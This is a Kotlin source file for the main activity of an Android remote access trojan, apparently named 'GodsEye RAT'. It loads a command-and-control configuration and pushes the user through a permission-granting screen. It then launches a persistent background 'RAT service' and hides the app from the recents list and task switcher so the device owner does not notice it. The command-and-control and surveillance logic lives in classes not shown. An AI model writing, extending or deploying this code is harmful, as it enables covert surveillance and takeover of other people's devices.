package com.godseye.rat

import android.app.Activity
import android.content.Intent
import android.os.Build
import android.os.Bundle

class MainActivity : Activity() {

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // 1. Load C2 config from bundled asset
        Config.load(this)

        // 2. If permissions not yet granted, ask for them first
        if (!PermissionGate.hasAll(this)) {
            startActivity(Intent(this, PermActivity::class.java))
            finish()
            return
        }

        // 3. Bootstrap
        bootstrap()
    }

    private fun bootstrap() {
        // Start the core RAT service
        val svc = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(svc)
        } else {
            startService(svc)
        }

        // Vanish from recents and task switcher
        moveTaskToBack(true)
        finish()
    }
}
